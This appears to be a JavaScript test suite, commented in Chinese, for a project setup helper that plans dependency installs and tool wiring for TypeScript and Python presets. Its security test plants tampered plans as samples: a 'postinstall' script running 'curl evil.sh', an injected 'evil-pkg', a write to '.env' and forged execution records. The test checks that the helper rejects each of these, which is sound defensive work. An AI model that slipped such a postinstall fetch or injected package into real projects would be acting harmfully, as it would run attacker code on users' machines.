  const pyPausePlan = planNamed(pyUninitialized, scan(pyUninitialized, { withJudgments: false }).file, 'py-pause-plan.json');
  assert.ok(pyPausePlan.plan.paused.some((p) => p.path === 'pyproject.toml' && p.state === 'uninitialized-python-project'));
  assert.equal(pyPausePlan.plan.actions.some((a) => ['dep-install', 'callable-check', 'baseline-check'].includes(a.action)), false);
  assert.equal(pyPausePlan.plan.actions.some((a) => a.block === 'pre-commit-hook'), false);
  assert.ok(pyPausePlan.plan.actions.some((a) => a.block === 'coding-standards'));

  // 3. 已有 package.json 补缺保留既有字段，且隐式 npm、非 pnpm/uv 锁文件或包管理器冲突直接阻断
  const existingUser = makeDeclarativeWorkspace(t, {
    pkg: { name: 'custom-app', version: '2.3.4', packageManager: 'pnpm@9.0.0', scripts: { dev: 'vite', test: 'vitest run' } },
    judgments: [],
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'no-install', testBaseline: 'not-run', slots: ALL_ACCEPT }
  });
  const patchPlan = planNamed(existingUser, scan(existingUser, { withJudgments: false }).file, 'patch.json');
  const pkgPatch = patchPlan.plan.actions.find((a) => a.action === 'manifest-patch' && a.path === 'package.json');
  assert.equal(pkgPatch.effect, 'patch');
  assert.equal(Object.hasOwn(pkgPatch.additions.scripts, 'test'), false, '已有 test 脚本不得覆写');
  assert.equal(Object.hasOwn(pkgPatch.additions.scripts, 'dev'), false);

  const implicitNpm = makeDeclarativeWorkspace(t, {
    pkg: { name: 'implicit-npm', scripts: { test: 'vitest run' } },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const implicitNpmRes = plan(implicitNpm, scan(implicitNpm, { withJudgments: false }).file, { expect: EXIT.ERROR });
  assert.match(implicitNpmRes.result.stderr, /MANIFEST_MANAGER_CONFLICT/);

  const conflictYarn = makeDeclarativeWorkspace(t, {
    pkg: { name: 'yarn-app', scripts: {} },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  fs.writeFileSync(path.join(conflictYarn.repo, 'yarn.lock'), '# yarn\n');
  const yarnRes = plan(conflictYarn, scan(conflictYarn, { withJudgments: false }).file, { expect: EXIT.ERROR });
  assert.match(yarnRes.result.stderr, /MANIFEST_MANAGER_CONFLICT/);

  const conflictPoetry = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "poetry-app"\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  fs.writeFileSync(path.join(conflictPoetry.repo, 'poetry.lock'), '# poetry\n');
  const poetryRes = plan(conflictPoetry, scan(conflictPoetry, { withJudgments: false }).file, { expect: EXIT.ERROR });
  assert.match(poetryRes.result.stderr, /MANIFEST_MANAGER_CONFLICT/);

  // 4. 父目录 pnpm-workspace.yaml 或冲突 verifyDepsBeforeRun 自动进 paused，绝不越界覆盖
  const wsParent = makeBareWorkspace(t);
  fs.writeFileSync(path.join(wsParent.root, 'pnpm-workspace.yaml'), 'packages:\n  - "repo"\n');
  fs.writeFileSync(path.join(wsParent.repo, 'package.json'), '{"name":"sub","private":true,"type":"module"}\n');
  const childAnswers = path.join(wsParent.out, 'answers.json');
  fs.writeFileSync(childAnswers, JSON.stringify({
    schema: 'lazypack-answers/1',
    origin: 'interactive',
    answers: { setup: { residentEntry: 'AGENTS.md', retention: null, preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT } } },
    rulings: []
  }));
  const childFacts = path.join(wsParent.out, 'facts.json');
  helper(wsParent, ['scan', '--cwd', wsParent.repo, '--out', childFacts], { expect: EXIT.OK });
  const childPlan = path.join(wsParent.out, 'child-plan.json');
  helper(wsParent, ['plan', '--cwd', wsParent.repo, '--facts', childFacts, '--answers', childAnswers, '--out', childPlan], { expect: EXIT.OK });
  assert.ok(readJson(childPlan).paused.some((p) => p.path === 'pnpm-workspace.yaml' && p.state === 'parent-workspace'));
});

test('Step 5.2：部分采纳去重安装、全拒绝零安装、一次重试恢复与失败不宣称完全回滚', (t) => {
  // 部分采纳：仅 format + lint（均归 biome）→ 只装 1 个包 @biomejs/biome@2.5.12，拒绝槽记 missing:preset:declined
  const partialWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'partial', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: { format: 'accept', lint: 'accept', type: 'decline', test: 'decline' } }
  });
  const partialPlan = planNamed(partialWs, scan(partialWs, { withJudgments: false }).file, 'partial.json');
  const pkgPatch = partialPlan.plan.actions.find((a) => a.action === 'manifest-patch' && a.path === 'package.json');
  assert.deepEqual(Object.keys(pkgPatch.additions.scripts).sort(), ['format', 'format:fix', 'lint', 'lint:fix']);
  const stubs1 = makeOfflineStubs(path.join(partialWs.out, 'stubs1'));
  const exec1 = execute(partialWs, partialPlan.file, partialPlan.plan, { env: stubs1.env });
  const calls1 = readCalls(stubs1.dir);
  assert.deepEqual(calls1.find((c) => c.argv[0] === 'add').argv, ['add', '-D', '@biomejs/biome@2.5.12']);
  assert.equal(calls1.filter((c) => c.argv[0] === 'exec').length, 1, 'biome 去重后只做一次可调用核验');
  assert.equal(exec1.resolvedSlots.type.provenance, 'missing:preset:declined');
  assert.equal(exec1.resolvedSlots.test.provenance, 'missing:preset:declined');

  // 重试 1 次成功（failInstallTimes: 1 → attempts: 2, status: installed）
  const retryWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'retry-ok', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const retryPlan = planNamed(retryWs, scan(retryWs, { withJudgments: false }).file, 'retry.json');
  const stubsRetry = makeOfflineStubs(path.join(retryWs.out, 'stubs'), { failInstallTimes: 1 });
  const execRetry = execute(retryWs, retryPlan.file, retryPlan.plan, { env: stubsRetry.env });
  assert.equal(execRetry.provision.install.attempts, 2);
  assert.equal(execRetry.provision.install.status, 'installed');
  assert.equal(verify(retryWs, retryPlan.file, { baseline: execRetry.baselinePath, execution: execRetry.executionPath }).report.outcome, 'partial');

  // 2 次均失败 → 统一归因 install-failed + residualFiles + rollbackClaim=false + partialWritePossible=true
  const failWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'install-fail', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const failPlan = planNamed(failWs, scan(failWs, { withJudgments: false }).file, 'fail.json');
  const stubsFail = makeOfflineStubs(path.join(failWs.out, 'stubs'), { failInstallTimes: 9, partialWrite: true });
  const execFail = execute(failWs, failPlan.file, failPlan.plan, { env: stubsFail.env });
  assert.equal(execFail.degraded, true);
  assert.equal(execFail.provision.install.attempts, 2);
  assert.equal(execFail.provision.install.status, 'failed');
  assert.equal(execFail.provision.install.rollbackClaim, false);
  assert.equal(execFail.provision.install.partialWritePossible, true);
  assert.ok(execFail.provision.install.residualFiles.includes('pnpm-lock.yaml'));
  assert.equal(verify(failWs, failPlan.file, { baseline: execFail.baselinePath, execution: execFail.executionPath, expect: EXIT.ERROR }).report.outcome, 'blocked');

  // 全拒绝分支：无 manifest、dep-install、callable、baseline、Hook 与生效动作
  const declineWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'all-decline', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: { format: 'decline', lint: 'decline', type: 'decline', test: 'decline' } }
  });
  const declinePlan = planNamed(declineWs, scan(declineWs, { withJudgments: false }).file, 'decline.json');
  assert.equal(declinePlan.plan.actions.some((a) => ['manifest-init', 'manifest-patch', 'dep-install', 'callable-check', 'baseline-check', 'git-config-set'].includes(a.action)), false);
});

test('Step 5.3 & Step 5.4：单工具可调用失败精准隔离、pytest 退出 5 与 vitest 零测试 not-ready 不降级 wired、not-run 与 postManifestFactsFp', (t) => {
  // Step 5.3：dep-install 成功，仅 tsc --version 失败 → type 为 install-failed，format/lint/test 保持 wired
  const callFailWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'call-fail', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const callPlan = planNamed(callFailWs, scan(callFailWs, { withJudgments: false }).file, 'call-fail.json');
  const callStubs = makeOfflineStubs(path.join(callFailWs.out, 'stubs'), { failCallableTools: ['tsc'] });
  const callExec = execute(callFailWs, callPlan.file, callPlan.plan, { env: callStubs.env });
  assert.equal(callExec.resolvedSlots.format.state, 'wired');
  assert.equal(callExec.resolvedSlots.lint.state, 'wired');
  assert.equal(callExec.resolvedSlots.test.state, 'wired');
  assert.equal(callExec.resolvedSlots.type.state, 'install-failed');
  assert.equal(callExec.provision.baseline.type.status, 'not-run');
  const callVer = verify(callFailWs, callPlan.file, { baseline: callExec.baselinePath, execution: callExec.executionPath, expect: EXIT.ERROR });
  assert.equal(callVer.report.outcome, 'blocked');

  // Step 5.4：TS vitest 零用例（summaryTag: not-ready）、lint 基线失败不阻断 verify、testBaseline=not-run 跳过测试
  const tsBaseWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'ts-baseline', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const tsBasePlan = planNamed(tsBaseWs, scan(tsBaseWs, { withJudgments: false }).file, 'ts-base.json');
  const tsBaseStubs = makeOfflineStubs(path.join(tsBaseWs.out, 'stubs'), { vitestNoTests: true, failBaselineSlots: ['lint'] });
  const tsBaseExec = execute(tsBaseWs, tsBasePlan.file, tsBasePlan.plan, { env: tsBaseStubs.env });
  assert.equal(tsBaseExec.provision.baseline.test.status, 'failed (ExitCode 1: no test files found)');
  assert.equal(tsBaseExec.provision.baseline.test.summaryTag, 'not-ready');
  assert.equal(tsBaseExec.provision.baseline.lint.status, 'failed');
  assert.equal(tsBaseExec.resolvedSlots.test.state, 'wired', 'not-ready 不得作为 Hook 门禁状态');
  assert.equal(tsBaseExec.resolvedSlots.lint.state, 'wired', '门禁基线检查失败不得将已接线槽改回 install-failed');
  const tsBaseVer = verify(tsBaseWs, tsBasePlan.file, { baseline: tsBaseExec.baselinePath, execution: tsBaseExec.executionPath, expect: EXIT.OK });
  assert.equal(tsBaseVer.report.outcome, 'partial');
  assert.equal(tsBaseVer.report.slots.find((s) => s.slot === 'test').baseline.summaryTag, 'not-ready');

  // testBaseline=not-run 不执行 vitest 基线，且授权 --hook-run authorized 在 manifest-patch 后用 postManifestFactsFp 通过
  const pyBaseWs = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "py-base"\nversion = "0.1.0"\nrequires-python = ">=3.12"\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'not-run', slots: ALL_ACCEPT }
  });
  const pyBasePlan = planNamed(pyBaseWs, scan(pyBaseWs, { withJudgments: false }).file, 'py-notrun.json');
  const pyBaseStubs = makeOfflineStubs(path.join(pyBaseWs.out, 'stubs'));
  const pyBaseExec = execute(pyBaseWs, pyBasePlan.file, pyBasePlan.plan, { env: pyBaseStubs.env });
  assert.equal(pyBaseExec.provision.baseline.test.status, 'not-run');
  assert.equal(readCalls(pyBaseStubs.dir).some((c) => c.bin === 'uv' && c.argv[2] === 'pytest' && c.argv[3] !== '--version'), false);

  // Python pytest 退出码 5
  const pyExit5Ws = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "py-exit5"\nversion = "0.1.0"\nrequires-python = ">=3.12"\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const py5Plan = planNamed(pyExit5Ws, scan(pyExit5Ws, { withJudgments: false }).file, 'py5.json');
  const py5Stubs = makeOfflineStubs(path.join(pyExit5Ws.out, 'stubs'), { pytestExit5: true });
  const py5Exec = execute(pyExit5Ws, py5Plan.file, py5Plan.plan, { env: py5Stubs.env });
  assert.equal(py5Exec.provision.baseline.test.status, 'failed (no tests collected)');
  assert.equal(py5Exec.resolvedSlots.test.state, 'wired');
  assert.equal(verify(pyExit5Ws, py5Plan.file, { baseline: py5Exec.baselinePath, execution: py5Exec.executionPath, expect: EXIT.OK }).report.outcome, 'partial');

  // --hook-run authorized 结合 postManifestFactsFp（先通过合法授权实跑 → done，再测 package.json 篡改 → TARGET_FACTS_DRIFT_BLOCKED）
  const authWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'auth-post', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const authPlan = planNamed(authWs, scan(authWs, { withJudgments: false }).file, 'auth.json');
  assert.ok(authPlan.plan.postManifestFactsFp, 'manifest-patch 应生成 postManifestFactsFp');
  const authStubs = makeOfflineStubs(path.join(authWs.out, 'stubs'));
  const authExec = execute(authWs, authPlan.file, authPlan.plan, { env: authStubs.env });
  const authPass = verify(authWs, authPlan.file, { baseline: authExec.baselinePath, execution: authExec.executionPath, hookRun: 'authorized', env: authStubs.env, expect: EXIT.OK });
  assert.equal(authPass.report.outcome, 'done', `postManifestFactsFp 匹配时 --hook-run authorized 应得 done：${JSON.stringify(authPass.report.checks)}`);
  assert.equal(checkOf(authPass.report, 'hook-runtime').status, 'passed');

  const pkgPath = path.join(authWs.repo, 'package.json');
  const patchedPkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
  patchedPkg.scripts.format = 'echo tampered';
  fs.writeFileSync(pkgPath, `${JSON.stringify(patchedPkg, null, 2)}\n`);
  const driftVer = verify(authWs, authPlan.file, { baseline: authExec.baselinePath, execution: authExec.executionPath, hookRun: 'authorized', expect: EXIT.ERROR });
  assert.equal(checkOf(driftVer.report, 'hook-runtime').code, 'TARGET_FACTS_DRIFT_BLOCKED');
});

test('Step 5.1–5.4 安全防线：计划动作篡改、越序、伪造 execution 与单一事实源加载校验', async (t) => {
  const ws = makeDeclarativeWorkspace(t, {
    pkg: { name: 'sec', version: '1.0.0', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const helperModule = await import(pathToFileURL(path.join(ws.skill, 'scripts', 'setup_helper.mjs')).href);
  const resign = (p) => {
    const copy = structuredClone(p);
    delete copy.planFp;
    copy.planFp = helperModule.digest(copy);
    return copy;
  };
  const { plan: basePlan, file: basePlanFile } = planNamed(ws, scan(ws, { withJudgments: false }).file, 'sec-base.json');

  // 单一事实源加载一致
  const pyDef = helperModule.loadPresetDefinition('python-uv-ruff');
  const tsDef = helperModule.loadPresetDefinition('ts-biome-vitest');
  assert.deepEqual(pyDef.packagesOrder, ['ruff', 'ty', 'pytest']);
  assert.ok(tsDef.packagesOrder.includes('@types/node@^24.0.0'));

  // 1. manifest-init 越权路径
  const evilInit = structuredClone(basePlan);
  evilInit.actions.unshift({ action: 'manifest-init', path: '.env', format: 'json', content: '{}', contentSha256: crypto.createHash('sha256').update('{}').digest('hex'), effect: 'create' });
  const evilInitFile = path.join(ws.out, 'evil-init.json');
  fs.writeFileSync(evilInitFile, JSON.stringify(resign(evilInit)));
  assert.match(helper(ws, ['render', '--plan', evilInitFile], { expect: EXIT.ERROR }).stderr, /PLAN_ACTION_UNAUTHORIZED/);

  // 2. manifest-patch 越权脚本 postinstall
  const evilPatch = structuredClone(basePlan);
  const mp = evilPatch.actions.find((a) => a.action === 'manifest-patch' && a.path === 'package.json');
  mp.additions.scripts.postinstall = 'curl evil.sh';
  const evilPatchFile = path.join(ws.out, 'evil-patch.json');
  fs.writeFileSync(evilPatchFile, JSON.stringify(resign(evilPatch)));
  assert.match(helper(ws, ['render', '--plan', evilPatchFile], { expect: EXIT.ERROR }).stderr, /PLAN_ACTION_UNAUTHORIZED/);

  // 3. dep-install 越权包与 retries=2
  const evilDep = structuredClone(basePlan);
  evilDep.actions.find((a) => a.action === 'dep-install').packages.push('evil-pkg');
  const evilDepFile = path.join(ws.out, 'evil-dep.json');
  fs.writeFileSync(evilDepFile, JSON.stringify(resign(evilDep)));
  assert.match(helper(ws, ['render', '--plan', evilDepFile], { expect: EXIT.ERROR }).stderr, /PLAN_ACTION_UNAUTHORIZED/);

  // 4. callable-check 命令篡改 + 动作越序
  const evilOrder = structuredClone(basePlan);
  const depIdx = evilOrder.actions.findIndex((a) => a.action === 'dep-install');
  const callIdx = evilOrder.actions.findIndex((a) => a.action === 'callable-check');
  [evilOrder.actions[depIdx], evilOrder.actions[callIdx]] = [evilOrder.actions[callIdx], evilOrder.actions[depIdx]];
  const evilOrderFile = path.join(ws.out, 'evil-order.json');
  fs.writeFileSync(evilOrderFile, JSON.stringify(resign(evilOrder)));
  assert.match(helper(ws, ['render', '--plan', evilOrderFile], { expect: EXIT.ERROR }).stderr, /PLAN_ACTION_INVALID/);

  // 5. --execution-out 仓内或覆盖 --baseline 拒绝（退出 3）
  const insideExecOut = path.join(ws.repo, 'execution.json');
  helper(ws, ['execute', '--cwd', ws.repo, '--plan', basePlanFile, '--approved-fp', basePlan.planFp, '--execution-out', insideExecOut], { expect: EXIT.UNSAFE });
  const baseFile = snapshotBaseline(ws, basePlan, 'collide');
  helper(ws, ['execute', '--cwd', ws.repo, '--plan', basePlanFile, '--approved-fp', basePlan.planFp, '--baseline', baseFile, '--execution-out', baseFile], { expect: EXIT.UNSAFE });

  // 6. 伪造 --execution（dep-install failed 但 resolvedSlots 或 callable.ok 宣称 wired）→ EXECUTION_DRIFT_BLOCKED
  const stubs = makeOfflineStubs(path.join(ws.out, 'stubs'), { failInstall: true });
  const realExecOut = path.join(ws.out, 'real-exec.json');
  execute(ws, basePlanFile, basePlan, { baseline: baseFile, executionOut: realExecOut, env: stubs.env });
  const forged = readJson(realExecOut);
  forged.resolvedSlots.format = { state: 'wired', command: 'pnpm run format', provenance: 'wired:preset:recommended' };
  const forgedFile = path.join(ws.out, 'forged-exec.json');
  fs.writeFileSync(forgedFile, JSON.stringify(forged, null, 2));
  const badVer = verify(ws, basePlanFile, { baseline: baseFile, execution: forgedFile, expect: EXIT.ERROR });
  assert.equal(badVer.report, null);
  assert.match(badVer.result.stderr, /EXECUTION_DRIFT_BLOCKED/);

  const forgedCallable = readJson(realExecOut);
  forgedCallable.provision.callable.biome.ok = true;
  const forgedCallableFile = path.join(ws.out, 'forged-callable.json');
  fs.writeFileSync(forgedCallableFile, JSON.stringify(forgedCallable, null, 2));
  const badVer2 = verify(ws, basePlanFile, { baseline: baseFile, execution: forgedCallableFile, expect: EXIT.ERROR });
  assert.equal(badVer2.report, null);
  assert.match(badVer2.result.stderr, /EXECUTION_DRIFT_BLOCKED/);
});

function populateReadyEnv(repo, presetId, tools, { executable = true } = {}) {
  const mode = executable ? 0o755 : 0o644;
  if (presetId === 'ts-biome-vitest') {
    const binDir = path.join(repo, 'node_modules', '.bin');
    fs.mkdirSync(binDir, { recursive: true });
    for (const tool of tools) {
      const toolPath = path.join(binDir, tool);
      fs.writeFileSync(toolPath, '#!/bin/sh\n', 'utf8');
      if (!IS_WINDOWS) fs.chmodSync(toolPath, mode);
      if (IS_WINDOWS) fs.writeFileSync(path.join(binDir, `${tool}.cmd`), '@echo off\r\n', 'utf8');
    }
  } else {
    const binDir = path.join(repo, '.venv', IS_WINDOWS ? 'Scripts' : 'bin');
    fs.mkdirSync(binDir, { recursive: true });
    for (const tool of tools) {
      const toolPath = path.join(binDir, IS_WINDOWS ? `${tool}.exe` : tool);
      fs.writeFileSync(toolPath, '', 'utf8');
      if (!IS_WINDOWS) fs.chmodSync(toolPath, mode);
    }
  }
}

async function resignHelperPlan(ws, planObj) {
  const helperModule = await import(pathToFileURL(path.join(ws.skill, 'scripts', 'setup_helper.mjs')).href);
  const copy = structuredClone(planObj);
  delete copy.planFp;
  copy.planFp = helperModule.digest(copy);
  return copy;
}

test('pyproject.toml 含 [tool.poetry]（无 poetry.lock）也触发 MANIFEST_MANAGER_CONFLICT', (t) => {
  const pyPoetry = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "poetry-toml"\n[tool.poetry]\nname = "poetry-toml"\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  assert.match(plan(pyPoetry, scan(pyPoetry, { withJudgments: false }).file, { expect: EXIT.ERROR }).result.stderr, /MANIFEST_MANAGER_CONFLICT/);
});

test('pnpm-workspace.yaml 含 packages: 时 TS 配方干净退出，保留 package.json 并保留通用纪律', (t) => {
  const wsPaused = makeDeclarativeWorkspace(t, {
    pkg: { name: 'ws-sub', packageManager: 'pnpm@12.3.4', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  fs.writeFileSync(path.join(wsPaused.repo, 'pnpm-workspace.yaml'), 'packages:\n  - "apps/*"\n');
  const wsPausedPlan = planNamed(wsPaused, scan(wsPaused, { withJudgments: false }).file, 'ws-paused.json');
  assert.ok(wsPausedPlan.plan.paused.some((p) => p.path === 'pnpm-workspace.yaml' && p.state === 'paused'));
  assert.ok(wsPausedPlan.plan.paused.some((p) => p.path === 'package.json' && p.state === 'workspace-paused'));
  assert.equal(wsPausedPlan.plan.actions.some((a) => ['manifest-init', 'manifest-patch', 'dep-install', 'callable-check', 'baseline-check'].includes(a.action)), false);
  assert.ok(wsPausedPlan.plan.actions.some((a) => a.block === 'coding-standards'));
});

test('空 TS 新仓在 Phase 0 创建 src/、写入具体 render 值与双 tsconfig', (t) => {
  const emptyTs = makeDeclarativeWorkspace(t, {
    pkg: null,
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: true, installPolicy: 'no-install', testBaseline: 'not-run', slots: ALL_ACCEPT }
  });
  const emptyPlan = planNamed(emptyTs, scan(emptyTs, { withJudgments: false }).file, 'empty-ts.json');
  assert.equal(emptyPlan.plan.actions[0].action, 'directory-create-if-absent');
  assert.equal(emptyPlan.plan.actions[0].path, 'src');
  const emptyPkg = JSON.parse(emptyPlan.plan.actions.find((a) => a.path === 'package.json').content);
  assert.equal(emptyPkg.scripts.format, 'biome format src');
  const emptyTsc = JSON.parse(emptyPlan.plan.actions.find((a) => a.path === 'tsconfig.json').content);
  assert.deepEqual(emptyTsc.include, ['src/**/*']);
  const renderOut = helper(emptyTs, ['render', '--plan', emptyPlan.file], { expect: EXIT.OK }).stdout;
  assert.match(renderOut, /packageManager="pnpm@12\.3\.4"/);
  assert.match(renderOut, /scripts\.format="biome format src"/);
  execute(emptyTs, emptyPlan.file, emptyPlan.plan, { env: makeOfflineStubs(path.join(emptyTs.out, 'stubs')).env });
  assert.ok(fs.statSync(path.join(emptyTs.repo, 'src')).isDirectory(), 'execute 应创建空新仓的 src 目录');
});

test('package.json 无损修补保留大整数精度与既有一行格式', (t) => {
  const losslessWs = makeDeclarativeWorkspace(t, {
    pkg: null,
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'no-install', testBaseline: 'not-run', slots: ALL_ACCEPT }
  });
  const rawPkgText = '{\r\n  "name": "lossless-app",\r\n  "bigId": 9007199254740993,\r\n  "packageManager": "pnpm@9.0.0",\r\n  "scripts": {\r\n    "custom": "echo ok"\r\n  }\r\n}\r\n';
  fs.writeFileSync(path.join(losslessWs.repo, 'package.json'), rawPkgText, 'utf8');
  const losslessPlan = planNamed(losslessWs, scan(losslessWs, { withJudgments: false }).file, 'lossless.json');
  assert.match(helper(losslessWs, ['render', '--plan', losslessPlan.file], { expect: EXIT.OK }).stdout, /scripts\.format="biome format \."/);
  execute(losslessWs, losslessPlan.file, losslessPlan.plan, { env: makeOfflineStubs(path.join(losslessWs.out, 'stubs')).env });
  const patchedPkgRaw = fs.readFileSync(path.join(losslessWs.repo, 'package.json'), 'utf8');
  assert.ok(patchedPkgRaw.includes('"bigId": 9007199254740993'), '无损修补不得将大整数 9007199254740993 舍入为 9007199254740992');
});

test('pnpm-workspace.yaml 引号键/值认 noop，flow YAML 进 paused', (t) => {
  const quotedWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'quoted-ws', packageManager: 'pnpm@12.3.4', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'no-install', testBaseline: 'not-run', slots: ALL_ACCEPT }
  });
  fs.writeFileSync(path.join(quotedWs.repo, 'pnpm-workspace.yaml'), "'verifyDepsBeforeRun': \"error\" # keep\n", 'utf8');
  const quotedPlan = planNamed(quotedWs, scan(quotedWs, { withJudgments: false }).file, 'quoted-ws.json');
  assert.equal(quotedPlan.plan.actions.find((a) => a.path === 'pnpm-workspace.yaml').effect, 'noop');

  fs.writeFileSync(path.join(quotedWs.repo, 'pnpm-workspace.yaml'), '{ packages: ["apps/*"] }\n', 'utf8');
  const flowPlan = planNamed(quotedWs, scan(quotedWs, { withJudgments: false }).file, 'flow-ws.json');
  assert.ok(flowPlan.plan.paused.some((p) => p.path === 'pnpm-workspace.yaml' && p.state === 'paused'));
});

test('冲突伴生脚本触发 MANIFEST_CONFLICT 且暂停槽位拒绝被 preset accept（SLOT_PAUSED_CONFLICT）', (t) => {
  const conflictFix = makeDeclarativeWorkspace(t, {
    pkg: { name: 'conflict-fix', packageManager: 'pnpm@12.3.4', scripts: { 'format:fix': 'prettier --write .' } },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  assert.match(plan(conflictFix, scan(conflictFix, { withJudgments: false }).file, { expect: EXIT.ERROR }).result.stderr, /MANIFEST_CONFLICT/);

  const pausedSlotWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'paused-slot', packageManager: 'pnpm@12.3.4', scripts: { lint: 'eslint .' } },
    judgments: [
      { id: 'j-pause', about: 'cmd:package.json#scripts.lint', kind: 'coverage', value: { slots: ['lint'], compliant: false }, source: 'ai', basis: '不合规脚本应暂停 lint' }
    ],
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'no-install', testBaseline: 'not-run', slots: ALL_ACCEPT }
  });
  const pausedFacts = scan(pausedSlotWs, { withJudgments: true }).file;
  assert.match(plan(pausedSlotWs, pausedFacts, { expect: EXIT.ERROR }).result.stderr, /SLOT_PAUSED_CONFLICT/);
});

test('已声明包去重安装与无本地环境同步：部分过滤、缺环境触发 install/sync、环境就绪才省略 dep-install', (t) => {
  // 1. 部分预声明 devDependencies → 仅补装未声明包
  const partialDeclWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'decl-partial', packageManager: 'pnpm@12.3.4', devDependencies: { typescript: '^6.0.0', '@biomejs/biome': '^2.0.0' } },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const partialPlan = planNamed(partialDeclWs, scan(partialDeclWs, { withJudgments: false }).file, 'decl-partial.json');
  const partialDep = partialPlan.plan.actions.find((a) => a.action === 'dep-install');
  assert.equal(partialDep.packages.some((p) => p.startsWith('typescript@') || p.startsWith('@biomejs/biome@')), false);

  // 2. TS 清单已全部声明但缺少 node_modules → 生成 packages=[] 的 pnpm install 并实跑，不静默跳过安装
  const tsSyncWs = makeDeclarativeWorkspace(t, {
    pkg: {
      name: 'ts-sync-needed',
      packageManager: 'pnpm@12.3.4',
      devDependencies: { '@biomejs/biome': '^2.5.0', typescript: '^6.0.0', '@types/node': '^24.0.0', vitest: '^5.0.0', vite: '^8.0.0' }
    },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const tsSyncPlan = planNamed(tsSyncWs, scan(tsSyncWs, { withJudgments: false }).file, 'ts-sync.json');
  const tsSyncDep = tsSyncPlan.plan.actions.find((a) => a.action === 'dep-install');
  assert.ok(tsSyncDep, 'package.json 已声明全部依赖但缺少 node_modules 时仍须生成 dep-install');
  assert.deepEqual(tsSyncDep.packages, []);
  assert.equal(tsSyncDep.command, 'pnpm install');
  const tsSyncRender = helper(tsSyncWs, ['render', '--plan', tsSyncPlan.file], { expect: EXIT.OK }).stdout;
  assert.match(tsSyncRender, /仅同步清单已声明依赖/);
  const tsSyncStubs = makeOfflineStubs(path.join(tsSyncWs.out, 'stubs'));
  const tsSyncExec = execute(tsSyncWs, tsSyncPlan.file, tsSyncPlan.plan, { env: tsSyncStubs.env });
  assert.equal(tsSyncExec.provision.install.status, 'installed');
  assert.ok(readCalls(tsSyncStubs.dir).some((c) => c.bin === 'pnpm' && c.argv[0] === 'install'));
  assert.equal(verify(tsSyncWs, tsSyncPlan.file, { baseline: tsSyncExec.baselinePath, execution: tsSyncExec.executionPath, expect: EXIT.OK }).report.outcome, 'partial');

  // 3. TS 清单全部声明且 node_modules/.bin 工具均就绪 → 省略 dep-install 并直接跑 callable-check
